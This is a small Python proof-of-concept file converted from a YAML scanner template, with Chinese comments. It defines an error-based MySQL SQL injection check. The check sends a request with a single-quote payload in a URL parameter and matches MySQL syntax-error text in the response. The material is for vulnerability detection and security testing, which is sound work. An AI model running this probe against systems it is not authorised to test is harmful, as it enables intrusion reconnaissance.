# -*- coding: utf-8 -*-
# POC: SQL注入-报错型(单引号)  [severity: high]
# 源文件: sqli-error-mysql.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'sqli-error-mysql',
 'info': {'name': 'SQL注入-报错型(单引号)', 'author': 'vuln4', 'severity': 'high', 'tags': 'sqli'},
 'http': [{'method': 'GET',
           'path': ["{{TargetURL}}?{{param}}=1'"],
           'matchers-condition': 'and',
           'matchers': [{'type': 'word',
                         'part': 'body',
                         'words': ['you have an error in your sql syntax', 'SQL syntax']}]}]}
